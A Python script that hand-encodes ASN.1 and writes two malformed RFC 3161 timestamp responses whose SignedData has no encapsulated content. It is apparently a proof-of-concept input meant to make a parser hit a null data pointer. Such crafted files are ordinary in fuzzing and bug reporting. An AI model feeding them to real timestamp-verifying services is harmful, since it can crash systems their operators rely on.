import sys

def tlv(tag, content):
    n = len(content)
    if n < 0x80:
        return bytes([tag, n]) + content
    lb = n.to_bytes((n.bit_length()+7)//8, 'big')
    return bytes([tag, 0x80 | len(lb)]) + lb + content

def oid(s):
    parts = [int(x) for x in s.split('.')]
    out = bytes([40*parts[0] + parts[1]])
    for p in parts[2:]:
        enc = []
        enc.append(p & 0x7f)
        p >>= 7
        while p:
            enc.append(0x80 | (p & 0x7f))
            p >>= 7
        out += bytes(reversed(enc))
    return tlv(0x06, out)

signed_data_oid = oid('1.2.840.113549.1.7.2')      # id-signedData
tstinfo_oid     = oid('1.2.840.113549.1.9.16.1.4') # id-ct-TSTInfo

# inner ContentInfo: SEQUENCE { OID id-ct-TSTInfo }  -- NO [0] content field
inner_ci = tlv(0x30, tstinfo_oid)

# SignedData ::= SEQUENCE { version, digestAlgorithms SET, encapContentInfo, signerInfos SET }
sd = tlv(0x30, tlv(0x02, b'\x03') + tlv(0x31, b'') + inner_ci + tlv(0x31, b''))
token = tlv(0x30, signed_data_oid + tlv(0xa0, sd))   # ContentInfo signedData

# TS_RESP ::= SEQUENCE { statusInfo SEQUENCE { status INTEGER 0 }, token PKCS7 }
status_info = tlv(0x30, tlv(0x02, b'\x00'))
resp = tlv(0x30, status_info + token)

open('ts-noecontent.tsr', 'wb').write(resp)
print(len(resp), resp.hex())

# variant B: content type id-data (ADB entry) but no content -> d.data NULL
inner_ci2 = tlv(0x30, oid('1.2.840.113549.1.7.1'))
sd2 = tlv(0x30, tlv(0x02, b'\x01') + tlv(0x31, b'') + inner_ci2 + tlv(0x31, b''))
token2 = tlv(0x30, signed_data_oid + tlv(0xa0, sd2))
resp2 = tlv(0x30, status_info + token2)
open('ts-data-nocontent.tsr', 'wb').write(resp2)
print(len(resp2), resp2.hex())
